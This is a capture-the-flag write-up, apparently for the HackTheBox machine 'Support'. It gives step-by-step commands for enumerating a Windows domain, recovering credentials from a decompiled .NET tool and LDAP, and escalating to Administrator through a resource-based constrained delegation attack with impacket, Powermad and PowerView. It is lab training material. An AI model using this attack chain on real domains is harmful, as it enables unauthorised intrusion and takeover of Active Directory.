# SUPPORT

Let's map the domain name to the IP in /etc/hosts

![sudo vim /etc/hosts](./immagini/1-hosts.png)

We scan the ports and realize that it is a Windows domain machine

![nmap -sV -oN scan.nmap support.htb](./immagini/2-scansione.png)

From Metasploit we try to brute force the users on port 88, Kerberos, and we find Guest, Support and Administrator

![](./immagini/3-kerberos_users.png)

With crackmapexec we enumerate the shares and, with the Guest user, we can read 2 of them

![crackmapexec smb support.htb -u 'guest' -p '' --shares](./immagini/4-shares.png)

With smbclient we connect to the support-tools share and find an executable, UserInfo.exe; let's download it

![smbclient //support.htb/support-tools -U guest](./immagini/5-eseguibile.png)

We unzip the file and see that the executable is a Mono/.Net assembly file

![file UserInfo.exe](./immagini/6-tipoFile.png)

For convenience I will analyze this file from a Windows machine; we download the dnSpy-net project from GitHub to look at the executable's code

![](./immagini/7-dnspy.png)

We load the executable into dnSpy and find the encrypted password of the ldap user

![](./immagini/8-pswCriptata.png)

We go to CyberChef to decrypt the password by following the steps in the code, but in reverse

![](./immagini/9-cyberchef.png)

With the ldapsearch command we can look up all the information about all the objects in AD

![ldapsearch -H ldap://support.htb -x -D "ldap@support.htb" -w 'nvEfEK16^1aM4$e7AclUf8x$tRWxPWO1%lmz' -b "DC=support,DC=htb"](./immagini/10-ldapsearch.png)

Looking up information about the support user (which we already knew), we find its possible password in the 'info' field

![](./immagini/11-support_psw.png)

These credentials are valid for Windows Remote Management; from here we get the user flag

![evil-winrm -i support.htb -u support -p 'Ironside47pleasure40Watchful'](./immagini/12-user_flag.png)

We load PowerView.ps1 from evil-winrm and enable it with '. .\Powerview.ps1', then look at which rights we have in the domain and notice that we have full rights over the Shared Support Accounts group, of which we are a member

![Find-InterestingDomainAcl -ResolveGUIDs | ? { $_.IdentityReferenceName -match "$env:USERNAME" }](./immagini/13-AD_diritti.png)

We try the RBCD attack: we import and enable Powermad.ps1, as we did earlier with PowerView, and start by creating a fake computer

![New-MachineAccount -MachineAccount FAKECOMPUTER -Password $(ConvertTo-SecureString "Password123!" -AsPlainText -Force)](./immagini/14-nuovo_pc.png)

We write the SID of our new computer into the AllowedToActOnBehalfOfOtherIdentity attribute, so that the DC lets us authenticate as any user

![](./immagini/15-deleghe.png)

Now we can get Administrator's TGT on our machine to use it to authenticate

![impacket-getST -spn cifs/DC.support.htb -impersonate Administrator -dc-ip support.htb 'support.htb/FAKECOMPUTER$:Password123!'](./immagini/16-TGT.png)

We export the TGT into the KRB5CCNAME environment variable and connect to the target as Administrator

![impacket-psexec -k -no-pass support.htb/Administrator@DC.support.htb](./immagini/17-admin_shell.png)

We get the last flag

![](./immagini/18-root-flag.png)
